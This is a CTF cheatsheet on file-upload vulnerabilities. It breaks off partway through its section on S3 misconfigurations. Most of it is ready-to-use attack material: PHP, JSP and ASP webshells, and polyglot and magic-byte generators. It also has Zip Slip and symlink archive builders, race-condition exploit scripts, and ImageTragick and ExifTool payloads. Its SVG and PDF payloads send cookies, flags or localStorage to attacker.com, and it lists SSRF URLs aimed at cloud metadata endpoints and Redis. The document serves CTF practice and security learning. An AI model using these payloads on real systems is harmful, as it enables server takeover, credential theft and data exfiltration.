# 📁 File Upload Vulnerabilities — CTF Cheatsheet

> **Scope:** High-level CTF web challenges. Every scenario, every server, every creative chain.

---

## Table of Contents

1. [Recon & Fingerprinting](#1-recon--fingerprinting)
2. [Extension & MIME Bypasses](#2-extension--mime-bypasses)
3. [Server Config File Uploads](#3-server-config-file-uploads)
4. [Polyglot Files](#4-polyglot-files)
5. [Image Processing Attacks](#5-image-processing-attacks)
6. [Archive Attacks (Zip Slip, Symlinks, Tar)](#6-archive-attacks-zip-slip-symlinks-tar)
7. [Race Condition / TOCTOU](#7-race-condition--toctou)
8. [PHP-Specific Upload Chains](#8-php-specific-upload-chains)
9. [Java — Arbitrary File Write to RCE](#9-java--arbitrary-file-write-to-rce)
10. [SVG / XML Upload Attacks](#10-svg--xml-upload-attacks)
11. [PDF Upload Attacks](#11-pdf-upload-attacks)
12. [FFmpeg / Video Processing Attacks](#12-ffmpeg--video-processing-attacks)
13. [ExifTool CVE Chains](#13-exiftool-cve-chains)
14. [Upload + SSRF Chains](#14-upload--ssrf-chains)
15. [Cloud / S3 Upload Misconfigurations](#15-cloud--s3-upload-misconfigurations)
16. [Upload Path Traversal](#16-upload-path-traversal)
17. [Client-Side Upload Attacks (XSS, CSRF, CSP)](#17-client-side-upload-attacks-xss-csrf-csp)
18. [Language-Specific Non-PHP Shells](#18-language-specific-non-php-shells)
19. [Hard CTF Creative Chains](#19-hard-ctf-creative-chains)
20. [Tools Arsenal](#20-tools-arsenal)
21. [CTF Meta-Strategy & Checklist](#21-ctf-meta-strategy--checklist)

---

## 1. Recon & Fingerprinting

### Identify the Stack

```
X-Powered-By: PHP/8.1.3       → PHP
Server: gunicorn               → Python (Flask/Django)
Server: Kestrel                → .NET / ASP.NET Core
X-Aspnet-Version:              → ASP.NET
Server: WEBrick                → Ruby on Rails
Set-Cookie: PHPSESSID=         → PHP
Set-Cookie: JSESSIONID=        → Java
```

### Find Upload Surface

```bash
# Common upload endpoints
/upload  /api/upload  /file/upload  /media  /avatar
/import  /attach  /profile/picture  /admin/upload
/api/v1/files  /documents  /assets

# Fuzzing upload endpoints
ffuf -w /usr/share/seclists/Discovery/Web-Content/api-endpoints.txt \
     -u https://target.com/FUZZ -mc 200,302 -X POST

# Find accepted file types from HTML source
grep -i "accept=" source.html
grep -i "allowedtypes\|allowed_ext\|whitelist" source.*
```

### Key Questions

```
1. Where is the file stored? Same server? S3? CDN?
2. Is the file served back from the same origin?
3. Does the server process the file (resize, transcode, parse)?
4. What validation happens? Client-side? Server-side? Both?
5. Is the filename preserved? Renamed? Hashed?
6. Is the file accessible after upload?
7. What web server / framework is running?
```

---

## 2. Extension & MIME Bypasses

### PHP Extension Wordlist

```
# Standard double-extension / alternative extensions to try
.php .php2 .php3 .php4 .php5 .php6 .php7 .php8
.phtml .phar .pht .pgif .shtml .phtm .php%00.jpg
.php.jpg .php.png .php.gif .php.bak .php.swp
.PhP .pHp .PHP .PHp .pHP
.php;.jpg (semicolon trick — some servers)
.php%0a.jpg (newline injection)
.php\n.jpg
.php/. (IIS)
.php::$DATA (NTFS alternate data stream — Windows/IIS)
.php..... (trailing dots — Windows drops them)
.php   (trailing spaces)
```

### ASP/ASPX Extensions

```
.asp .aspx .cer .asa .ashx .ascx .asmx .shtml
.asp;.jpg  .aspx;.jpg
.asp%00.jpg
```

### JSP Extensions

```
.jsp .jspx .jspa .jsw .jsv .jspf .jtml
```

### Content-Type Bypass

```
# Change Content-Type header to any allowed type
Content-Type: image/jpeg
Content-Type: image/gif
Content-Type: image/png
Content-Type: text/plain     # sometimes allowed

# When only Content-Type is checked, keep .php extension + fake MIME type
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg
```

### Magic Bytes Bypass

Prepend magic bytes of an allowed format while keeping a `.php` extension:

```python
# GIF89a magic bytes + PHP payload
python3 -c "
import sys
sys.stdout.buffer.write(b'GIF89a' + b'<?php system(\$_GET[\"cmd\"]); ?>')
" > shell.php

# PNG magic bytes
python3 -c "
import sys
sys.stdout.buffer.write(b'\x89PNG\r\n\x1a\n' + b'<?php system(\$_GET[\"cmd\"]); ?>')
" > shell.php

# JPEG magic bytes
python3 -c "
import sys
sys.stdout.buffer.write(b'\xff\xd8\xff' + b'<?php system(\$_GET[\"cmd\"]); ?>')
" > shell.php

# PDF magic bytes (%PDF-)
echo -e '%PDF-1.4\n<?php system($_GET["cmd"]); ?>' > shell.php.pdf
```

### Null Byte Injection

```
# Old PHP (< 5.3.4) — null byte terminates the string
shell.php%00.jpg
shell.php\x00.jpg

# In multipart form data (Burp Repeater):
filename="shell.php%00.jpg"
# → server saves as "shell.php" + leftover ignored
```

### Double Extension Tricks

```
shell.jpg.php       # Apache serves as PHP if misconfigured
shell.php.jpg       # If only last ext checked → .jpg passes; if served as PHP somehow
shell.php%20.jpg    # URL-encoded space
shell.php.xxxjpg    # Unknown ext falls back to parent handler
```

---

## 3. Server Config File Uploads

### Apache — `.htaccess` Upload to RCE

Upload a malicious `.htaccess` file to redefine how files are handled:

```apache
# Method 1: Make .jpg files execute as PHP
AddType application/x-httpd-php .jpg
AddType application/x-httpd-php .rce

# Method 2: Make ALL files PHP
SetHandler application/x-httpd-php

# Method 3: Enable CGI execution
Options +ExecCGI
AddHandler cgi-script .sh .pl .py
AddType application/x-httpd-php .xyz

# Method 4: Override PHP engine version
AddHandler application/x-httpd-php74 .php
```

Then upload your webshell with the allowed extension (e.g., `shell.jpg` or `shell.rce`).

**Requirements:** `AllowOverride All` or `AllowOverride FileInfo Options` in Apache config.

```bash
# Detect AllowOverride in responses:
# If .htaccess is served → AllowOverride None (not exploitable this way)
# If 403 or processed → AllowOverride may be enabled
```

### Apache — `.htaccess` as XBM Polyglot (Insomnihack 2019)

`exif_imagetype()` can be tricked by XBM format (which looks like C #defines):

```xbm
#define payload_width 1337
#define payload_height 1337
AddType application/x-httpd-php .jpg
```

This is valid XBM (passes `exif_imagetype()`) AND a valid `.htaccess` file.

### Nginx — `nginx.conf` (if writable path exists)

```nginx
# If you can write to a location that Nginx includes:
location ~* \.jpg$ {
    add_header Content-Type text/html;
    # No direct PHP execution in nginx — need FPM or FCGI trick
}
```

Usually used with path confusion or symlink tricks rather than direct exec.

### IIS — `web.config` Upload

Upload a `web.config` file to get ASP.NET execution:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*"
              modules="IsapiModule"
              scriptProcessor="%windir%\system32\inetsrv\asp.dll"
              resourceType="Unspecified" requireAccess="Write"
              preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<%@ Language=VBScript %>
<% Response.Write(CreateObject("Wscript.Shell").Exec("cmd /c whoami").StdOut.ReadAll()) %>
```

### uWSGI — `.ini` Config Upload to RCE

If the server runs uWSGI and parses `.ini` files:

```ini
[uwsgi]
; RCE via exec operator
foo = @(exec://id > /tmp/pwned)

; Alternatively — write a webshell
foo = @(exec://cp /etc/passwd /var/www/html/out.txt)

; Read file contents
bar = @(fd://0)
```

Trigger: upload `uwsgi.ini` to a directory where uWSGI has auto-reload, or chain with a path that causes the ini to be parsed.

### Python — `.pth` File Upload

If the app runs Python and you can write to a directory in `sys.path`:

```
# .pth files in site-packages are executed at Python startup
import os; os.system("id > /tmp/pwned")
```

```bash
# Find likely .pth writable locations:
find / -name "*.pth" -writable 2>/dev/null
python3 -c "import sys; print(sys.path)"
```

---

## 4. Polyglot Files

A single file valid in multiple formats simultaneously.

### JPEG + PHP Polyglot

```bash
# Method 1: ExifTool comment injection
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.php.jpg

# Method 2: Append PHP to valid JPEG
cat legit.jpg > polyglot.php
echo '<?php system($_GET["cmd"]); ?>' >> polyglot.php

# Method 3: Use ImageMagick to embed
convert -size 1x1 xc:white \
  -comment '<?php system($_GET["cmd"]); ?>' \
  JPEG:shell.php.jpg
```

### PNG IDAT Chunk Injection

```python
#!/usr/bin/env python3
# Embeds PHP payload into PNG IDAT chunk
# Survives imagecopyresampled() if payload is in specific chunk position
import struct, zlib

def make_png_with_php(output_file):
    php = b'<?php system($_GET["cmd"]); ?>'
    
    def png_chunk(chunk_type, data):
        c = chunk_type + data
        return struct.pack('>I', len(data)) + c + struct.pack('>I', zlib.crc32(c) & 0xffffffff)
    
    png  = b'\x89PNG\r\n\x1a\n'
    png += png_chunk(b'IHDR', struct.pack('>IIBBBBB', 1, 1, 8, 2, 0, 0, 0))
    # Embed payload in tEXt chunk (survives many processors)
    png += png_chunk(b'tEXt', b'Comment\x00' + php)
    png += png_chunk(b'IDAT', zlib.compress(b'\x00\xff\xff\xff'))
    png += png_chunk(b'IEND', b'')
    
    with open(output_file, 'wb') as f:
        f.write(png)

make_png_with_php('payload.png')
```

### GIF89a + PHP Polyglot

```bash
# Simplest polyglot — GIF header + PHP code
printf 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif
# exif_imagetype() returns IMAGETYPE_GIF → passes check
# If served as PHP → executes
```

### XBM + .htaccess Polyglot (Advanced — Insomnihack 2019)

```xbm
#define payload_width 1337
#define payload_height 1337
<?php system($_GET["cmd"]); ?>
```

- Valid XBM image (passes `exif_imagetype()`)
- Valid `.htaccess` (Apache parses it)
- Valid PHP (if executed as PHP)

### PDF + PHP Polyglot

```bash
# %PDF- magic bytes + PHP — survives mime_content_type()
printf '%%PDF-1.4\n<?php system($_GET["cmd"]); ?>' > shell.php.pdf
# If PDF MIME is allowed AND the file is eventually included/executed
```

### ZIP + JPEG Polyglot

```python
# Used for PHAR deserialization (see deserialization cheatsheet)
# Also useful when upload validates JPEG header but stores as ZIP
import zipfile, io

jpeg_header = b'\xff\xd8\xff\xe0\x00\x10JFIF'
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as zf:
    zf.writestr('shell.php', '<?php system($_GET["cmd"]); ?>')
data = jpeg_header + buf.getvalue()
open('polyglot.jpg', 'wb').write(data)
```

---

## 5. Image Processing Attacks

### ImageMagick — ImageTragick (CVE-2016-3714)

```bash
# Classic ImageTragick — creates shell.mvg or shell.svg
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id; echo "1)'
pop graphic-context

# Modern payload (policy.xml may block some — test all)
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'https://attacker.com/x.jpg`curl attacker.com/$(id|base64)`'
pop graphic-context
```

**Check policy.xml restrictions:**

```xml
<!-- /etc/ImageMagick-7/policy.xml or /etc/ImageMagick/policy.xml -->
<!-- If these patterns are commented out or missing, many attacks work -->
<policy domain="coder" rights="none" pattern="EPHEMERAL" />
<policy domain="coder" rights="none" pattern="URL" />
<policy domain="coder" rights="none" pattern="HTTPS" />
<policy domain="coder" rights="none" pattern="MVG" />
<policy domain="coder" rights="none" pattern="MSL" />
```

### ImageMagick — MSL File → Webshell (Google CTF 2019 style)

```bash
# Step 1: Upload a PNG with PHP shell embedded in a comment
convert -size 100x100 \
  -comment '<?php eval($_GET["cmd"]); ?>' \
  rgba:/dev/urandom[0] /tmp/shell.png
# Upload → get path: /uploads/HASH/shell.png

# Step 2: Create MSL file that writes shell.png to webroot as .php
cat > payload.msl << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<image>
  <read filename="/uploads/HASH/shell.png" />
  <write filename="/var/www/html/shell.php" />
</image>
EOF

# Step 3: Create SVG referencing the MSL via phar or direct path
cat > trigger.svg << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg width="120px" height="120px">
  <image width="120" height="120" href="msl:/tmp/payload.msl" />
</svg>
EOF
# Upload trigger.svg → ImageMagick processes MSL → shell written to webroot
```

### ImageMagick — CVE-2022-44268 (Arbitrary File Read)

```bash
# Craft malicious PNG with profile pointing to server file
pip install pycairo  # or use pngcrush
pngcrush -text a "profile" "/etc/passwd" exploit.png

# Or use ImageMagick directly
convert -size 1x1 xc:white \
  -set profile /etc/passwd \
  exploit.png

# Upload exploit.png → server processes it with ImageMagick → download result
# Extract exfiltrated data:
identify -verbose downloaded.png | grep -i "profile\|hex"
python3 -c 'print(bytes.fromhex("HEXHERE").decode())'
```

### ImageMagick — LFI via text: format (SVG)

```svg
<?xml version="1.0" encoding="UTF-8"?>
<svg width="300px" height="300px" xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image width="300" height="300" href="text:/etc/passwd" />
</svg>
```

The `text:` pseudo-format reads any file and renders it as text in the output image.

### ImageMagick — SSRF via URL loading

```svg
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/" />
</svg>
```

### PIL/Pillow — Zip Bomb / ReDoS

```python
# Zip bomb as image to exhaust server memory
from PIL import Image
img = Image.new('RGB', (100000, 100000), color='white')
img.save('zipbomb.png')
# Upload → if server tries to process dimensions → OOM

# Note: more useful for DoS than flag reading
```

### LibreOffice / Office Processing

```xml
<!-- macro-enabled document if server processes DOCX/XLSX/ODS -->
<!-- .odt with macro: -->
```
Upload a `.odt` with an embedded macro if the server uses LibreOffice to convert documents to PDF.

---

## 6. Archive Attacks (Zip Slip, Symlinks, Tar)

### Zip Slip — Path Traversal in Archives

```python
#!/usr/bin/env python3
import zipfile

# Classic Zip Slip: write webshell to webroot
with zipfile.ZipFile('zipslip.zip', 'w') as zf:
    zf.write('/dev/null', '../../var/www/html/shell.php')
    # Or with actual content:
    info = zipfile.ZipInfo('../../var/www/html/shell.php')
    zf.writestr(info, '<?php system($_GET["cmd"]); ?>')

# Deeper traversal
with zipfile.ZipFile('deep.zip', 'w') as zf:
    zf.writestr('../../../../var/www/html/x.php',
                '<?php passthru($_GET["c"]); ?>')
```

```bash
# Using zip command line
zip traversal.zip nothing.txt
# Rename entry in zip with zipnote or Python
# Or use evilarc tool:
python evilarc.py shell.php -o traversal.zip -p "var/www/html/" -d 5
```

### Symlink Upload — File Read / Write

```bash
# Create a symbolic link inside a tar archive pointing to sensitive file
ln -s /etc/passwd symlink_passwd
tar -cvf symlink.tar symlink_passwd

# When extracted on server: symlink_passwd → /etc/passwd
# If the server then serves the extracted file, you read /etc/passwd

# Python version
import tarfile, os

def create_symlink_tar(target_path, output_tar):
    with tarfile.open(output_tar, 'w') as tf:
        info = tarfile.TarInfo(name='link')
        info.type = tarfile.SYMTYPE
        info.linkname = target_path   # where symlink points to
        tf.addfile(info)

create_symlink_tar('/etc/passwd', 'symlink.tar')
create_symlink_tar('/flag.txt', 'flag.tar')
```

### Zip Symlink Combination (Multi-Step)

```bash
# Step 1: Upload tar with symlink pointing to /var/www/html/
ln -s /var/www/html/ link_to_webroot
tar -cvf step1.tar link_to_webroot

# Step 2: Upload tar with shell.php targeting that symlink directory
tar -cvf step2.tar --transform 's|shell.php|link_to_webroot/shell.php|' shell.php
```

### Tar Wildcard Injection (if server untars with wildcard)

```bash
# If server does: tar xvf upload.tar -C /uploads/
# And if exec happens on filenames with leading '-' (rare but seen in CTFs):
echo 'chmod +x /tmp/pwned.sh' > pwned.sh
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh pwned.sh'
tar cf exploit.tar pwned.sh '--checkpoint=1' '--checkpoint-action=exec=sh pwned.sh'
```

### ZIP — Stored vs Deflated + Race

```python
# Zip with stored compression (no compression) for faster extraction
# Useful in race condition attacks (file exists longer before deletion)
import zipfile
with zipfile.ZipFile('race.zip', 'w', zipfile.ZIP_STORED) as zf:
    zf.writestr('shell.php', '<?php system($_GET["cmd"]); ?>')
```

---

## 7. Race Condition / TOCTOU

### Classic Race — Upload then Hit Before Deletion

```
Flow: upload file → server validates → server deletes OR renames
Attack: upload .php shell → before deletion, request it immediately
```

```python
#!/usr/bin/env python3
# Concurrent: upload + hit in tight loop
import threading, requests

TARGET = "http://target.com"
SHELL_URL = f"{TARGET}/uploads/shell.php"
UPLOAD_URL = f"{TARGET}/upload"

def upload():
    while True:
        files = {'file': ('shell.php', '<?php system($_GET["cmd"]); ?>', 'image/jpeg')}
        requests.post(UPLOAD_URL, files=files)

def hit():
    while True:
        r = requests.get(SHELL_URL + "?cmd=id")
        if "uid=" in r.text:
            print("RCE:", r.text)
            break

t1 = threading.Thread(target=upload)
t2 = threading.Thread(target=hit)
t1.start(); t2.start()
t1.join(); t2.join()
```

### Turbo Intruder Race (Burp)

```python
# Turbo Intruder script for synchronized race
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=True)
    
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    if 'uid=' in req.response:
        table.add(req)
```

### PHP `session.upload_progress` Race (HITCON 2018 style)

```
Flow:
1. PHP stores session data in /tmp/sess_<PHPSESSID>
2. During file upload, PHP writes PHP_SESSION_UPLOAD_PROGRESS into session
3. The session file temporarily contains attacker-controlled content
4. Race to include the session file before cleanup
```

```python
import io, sys, requests, threading

HOST = 'http://target.com'
SESSION = 'deadbeefdeadbeef'

PAYLOAD = '<?php system($_GET["cmd"]); ?>'
# The session key must be: PHP_SESSION_UPLOAD_PROGRESS
# The value gets embedded as-is

def upload():
    while True:
        data = {'PHP_SESSION_UPLOAD_PROGRESS': PAYLOAD}
        files = {'file': ('x.jpg', io.BytesIO(b'x' * 10000), 'image/jpeg')}
        cookies = {'PHPSESSID': SESSION}
        try:
            requests.post(HOST + '/upload', data=data, files=files, cookies=cookies)
        except: pass

def include():
    while True:
        # LFI the session file
        r = requests.get(HOST + f'/?file=/tmp/sess_{SESSION}&cmd=id', cookies={'PHPSESSID': SESSION})
        if 'uid=' in r.text:
            print(r.text)

threading.Thread(target=upload).start()
threading.Thread(target=include).start()
```

**Session file location variants:**

```
/tmp/sess_<PHPSESSID>
/var/lib/php/sessions/sess_<PHPSESSID>
/var/lib/php5/sessions/sess_<PHPSESSID>
/var/lib/php7/sessions/sess_<PHPSESSID>
```

### TOCTOU — Check then Use Gap

```
Server logic (vulnerable):
  1. move file to /tmp/uploads/random_name.jpg
  2. validate mime type of file  ← check
  3. [GAP — attacker's window]
  4. process / include file       ← use
```

```python
# Attack: in the GAP window, replace the file
import os, time

# If you have write access to /tmp (e.g., from another bug):
# Monitor directory, swap file atomically
import inotify.adapters

i = inotify.adapters.Inotify()
i.add_watch('/tmp/uploads')

for event in i.event_gen():
    if event and 'IN_CLOSE_WRITE' in event[1]:
        filename = event[3]
        # Atomically replace with PHP shell
        os.replace('/tmp/shell.php', f'/tmp/uploads/{filename}')
```

---

## 8. PHP-Specific Upload Chains

### Upload + LFI → RCE

```
Goal: Upload a file containing PHP. LFI to include it.

1. Upload shell.jpg with PHP content
   → File stored at /uploads/2024/shell.jpg

2. LFI endpoint: ?page=../../uploads/2024/shell.jpg
   → PHP executes embedded code
```

### Upload + PHP Wrappers

```
# If you can upload to a predictable path + control include():
?file=php://filter/convert.base64-encode/resource=/flag.txt
?file=data://text/plain,<?php system('id');?>
?file=zip://uploads/shell.zip%23shell.php
?file=phar://uploads/shell.phar/shell.php
```

### PHP Opcache Poisoning

```
Flow:
1. Server caches PHP files in /tmp/cache/<webroot_hash>/<filename>.php.bin
2. Upload a malicious .php.bin file matching the cached file's path
3. PHP serves the malicious opcache instead of the real file

Discovery:
- Find PHP version + zend_extension version from phpinfo()
- Compute opcache path: sha1(webroot_path)
- Upload .bin file to matching path
```

```python
# opcache path computation
import hashlib

webroot = '/var/www/html'
filename = 'index.php'
# opcache dir = /tmp/opcache/
hash_dir = hashlib.sha1(webroot.encode()).hexdigest()
opcache_path = f"/tmp/opcache/{hash_dir}/{filename}.bin"
print(opcache_path)
```

### PHP Temporary File + `/proc/self/fd`

```bash
# When a file is uploaded, PHP stores it in /tmp/phpXXXXXX
# The file descriptor is available at /proc/self/fd/N during request

# Chain: upload file → in same request, include /proc/self/fd/<N>
# The file descriptor number is predictable (starts at ~3, increases)

# Bruteforce: ?include=/proc/self/fd/3 ... /proc/self/fd/20
for i in range(3, 20):
    r = requests.get(TARGET + f'/?page=/proc/self/fd/{i}&cmd=id',
                     files={'upload': ('x.php', '<?php system($_GET["cmd"]); ?>')})
    # Send both in same request using multipart + include simultaneously
```

---

## 9. Java — Arbitrary File Write to RCE

### Writing a JSP Shell

```
If you have arbitrary file write (via Zip Slip, path traversal, etc.):
Write to: /var/lib/tomcat9/webapps/ROOT/shell.jsp
```

```jsp
<%@ page import="java.io.*,java.util.*" %>
<%
  String cmd = request.getParameter("cmd");
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c", cmd});
  BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
  StringBuilder sb = new StringBuilder();
  String line;
  while ((line = br.readLine()) != null) sb.append(line).append("\n");
  out.print(sb.toString());
%>
```

### Writing to Classpath → Deserialization Trigger

```
If you can write a serialized object to a directory that gets loaded:
Write to: /WEB-INF/classes/payload.class or /WEB-INF/lib/evil.jar
```

### Spring Boot — Actuator + File Write → Restart

```
1. Write malicious template to /tmp/templates/evil.html via arbitrary write
2. POST /actuator/restart to reload context (if management is exposed)
3. Rendered template executes SSTI
```

---

## 10. SVG / XML Upload Attacks

### SVG XSS

```svg
<svg xmlns="http://www.w3.org/2000/svg">
  <script>
    fetch('/api/flag').then(r=>r.text()).then(d=>
      fetch('https://attacker.com/?d='+btoa(d))
    )
  </script>
</svg>
```

```svg
<!-- Simpler XSS -->
<svg onload="alert(document.cookie)" xmlns="http://www.w3.org/2000/svg"/>

<!-- Steal localStorage -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>location='https://attacker.com/?l='+JSON.stringify(localStorage)</script>
</svg>
```

### SVG XXE → LFI

```svg
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### SVG SSRF

```svg
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image width="200" height="200"
         xlink:href="http://169.254.169.254/latest/meta-data/" />
</svg>
```

### SVG CSS Import + Data Leak (XS-Leak)

```svg
<svg xmlns="http://www.w3.org/2000/svg">
  <style>
    @import url('https://attacker.com/leak.css');
  </style>
</svg>
```

### XML Upload (DOCX / XLSX / ODT / SVG) — XXE

DOCX, XLSX, PPTX are ZIP archives containing XML. Inject XXE into the XML:

```python
import zipfile, shutil, os

# Unzip the DOCX
shutil.unpack_archive('template.docx', 'docx_unpacked', 'zip')

# Inject XXE into word/document.xml
xxe = '''<?xml version="1.0" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
'''
with open('docx_unpacked/word/document.xml', 'r') as f:
    content = f.read()
content = xxe + content.replace('<?xml version="1.0" encoding="UTF-8"?>', '')

with open('docx_unpacked/word/document.xml', 'w') as f:
    f.write(content)

# Repack as DOCX
shutil.make_archive('malicious', 'zip', 'docx_unpacked')
os.rename('malicious.zip', 'malicious.docx')
```

### SVG Font / Filter for CSS Injection

```svg
<svg xmlns="http://www.w3.org/2000/svg">
  <style>
    input[value^='a'] { background: url('https://attacker.com/?c=a'); }
    input[value^='b'] { background: url('https://attacker.com/?c=b'); }
    /* CSS attribute selector injection to leak CSRF tokens etc. */
  </style>
</svg>
```

---

## 11. PDF Upload Attacks

### PDF XSS (Client-Side)

If the PDF is opened in the browser (inline viewer):

```javascript
// Embed JavaScript in PDF via /JS or /AA (Additional Actions)
// Use PDF creator tools:
```

```bash
# Using qpdf or manual PDF crafting:
cat > payload.pdf << 'EOF'
%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>
endobj
4 0 obj
<< /Type /Action /S /JavaScript
   /JS (fetch('/flag').then(r=>r.text()).then(d=>location='https://attacker.com/?d='+btoa(d));) >>
endobj
xref
...
EOF
```

### PDF.js CVE-2024-4367 (CTF Akasec 2024 style)

If the app uses a vulnerable PDF.js version to render PDFs:

```
Vulnerability: Arbitrary JS execution via /FontMatrix in PDF
Payload: Escape FontMatrix value to inject JavaScript
```

```
# In the PDF /FontMatrix array value:
/FontMatrix [1 2 3 4 5 (0\); fetch\('/flag'\).then\(r=>r.text\(\)\).then\(f=>location='https://attacker.com/?f='+btoa\(f\)\); )]
```

### PDF XXE

```xml
<!-- Some PDF parsers (Apache FOP, iText) process embedded XML -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<fo:root xmlns:fo="http://www.w3.org/1999/XSL/Format">
  <fo:block>&xxe;</fo:block>
</fo:root>
```

---

## 12. FFmpeg / Video Processing Attacks

### FFmpeg HLS — SSRF + LFI

If the application processes video/audio with FFmpeg:

```bash
# Create a malicious AVI with embedded HLS playlist for SSRF
cat > ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/s3access
#EXT-X-ENDLIST
EOF

# Embed in AVI container:
python3 -c "
data = open('legit.avi', 'rb').read()
playlist = open('ssrf.m3u8', 'rb').read()
# Embed playlist reference into AVI file
" > malicious.avi
```

```bash
# Using ffmpeg directly to create malicious file:
ffmpeg -i 'http://attacker.com/ssrf.m3u8' -c copy malicious.avi
# Or using the concat protocol:
ffmpeg -i 'concat:http://attacker.com/a.ts|http://169.254.169.254/' malicious.avi
```

### FFmpeg AVI → File Read

```bash
# AVI with HLS that reads local file
cat > read_file.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
/etc/passwd
#EXT-X-ENDLIST
EOF
```

FFmpeg will try to open `/etc/passwd` as a media segment; error messages or processing output may leak contents.

### FFmpeg Concat + Socket / Named Pipe

```
# Advanced: concat protocol to internal services
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
```

---

## 13. ExifTool CVE Chains

### CVE-2021-22204 — ExifTool RCE (Pwn2Win 2021)

Affects ExifTool < 12.24. The DjVu file parser evaluates Perl code.

```bash
# Using public PoC
pip install pillow
git clone https://github.com/convisoappsec/CVE-2021-22204-exiftool
cd CVE-2021-22204-exiftool

# Edit exploit.py to set your command
# Then generate payload:
python3 exploit.py

# Prepend %PDF- magic bytes to bypass PDF-only checks:
echo -n '%PDF-' | cat - image.jpg > payload.pdf

# Or prepend GIF89a for image bypass
printf 'GIF89a' | cat - image.jpg > payload.gif
```

**Manual DjVu payload:**

```bash
# Create malicious DjVu with eval payload
cat > payload.djvu << 'EOF'
AT&TFORM\x00\x00\x00\x2cDJVMDIRM\x00\x00\x00\x18\x00\x01...
EOF
# Easier: use the PoC generator above

# Payload format (embedded in DjVu metadata):
# (metadata\n"\n" . `)id` . "\n")
```

### CVE-2022-23935 — ExifTool Shell Injection

Affects ExifTool < 12.38.

```
# If the filename contains a pipe character:
# exiftool processes the filename as a command
Filename: |touch /tmp/pwned|
# If app calls: exiftool $filename (unquoted)
```

### ExifTool Arbitrary Tag Injection

```bash
# Inject PHP into EXIF metadata
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg

# Multiple injection points
exiftool -Artist='<?php system($_GET[0]); ?>' \
         -Copyright='<?php phpinfo(); ?>' \
         -Description='<?php passthru($_POST["c"]); ?>' \
         shell_exif.jpg

# If app strips non-alphanumeric chars from Comment but not from other fields:
exiftool -Make='<?php system($_GET["c"]); ?>' image.jpg
```

---

## 14. Upload + SSRF Chains

### "Upload from URL" Feature → SSRF

```
If the app allows: "Upload image from URL"
→ Make the server request internal endpoints

Payloads for URL parameter:
http://localhost/admin
http://127.0.0.1:8080/
http://0.0.0.0:8080/
http://[::]:8080/
http://169.254.169.254/latest/meta-data/          ← AWS
http://metadata.google.internal/computeMetadata/   ← GCP
http://100.100.100.200/latest/meta-data/           ← Alibaba Cloud
http://fd00:ec2::254/latest/meta-data/             ← AWS IPv6
file:///etc/passwd
gopher://127.0.0.1:6379/_PING%0D%0A               ← Redis
dict://127.0.0.1:6379/INFO
```

### Upload URL + DNS Rebinding

```
1. Register domain: evil.attacker.com
2. First DNS response: → attacker server (passes same-origin check)
3. Switch DNS TTL to 0 and rebind to 127.0.0.1
4. Second DNS lookup (by server): → 127.0.0.1 (hits internal service)
```

### SVG Upload → SSRF via Image Loader

```svg
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://internal-service:8080/admin/config" />
</svg>
```

---

## 15. Cloud / S3 Upload Misconfigurations

### S3 Bucket CORS + Upload Permission

```bash
# If the upload goes directly to S3 and bucket is misconfigured:
curl -X PUT "https://s3.amazonaws.com/target-bucket/shell.php" \
     -H "Content-Type: text/plain" \
     --data '<?php system($_GET["cmd"]); ?>'

# If bucket allows public write:
aws s3 cp shell.php s3://target-bucket/ --acl public-read
```

### S3 Pre-signed URL Abuse

```
If the app generates pre-signed PUT URLs for direct browser upload:
- The pre-signed URL signs the bucket path, not the Content-Type
- If Content-Type validation is client-side only:
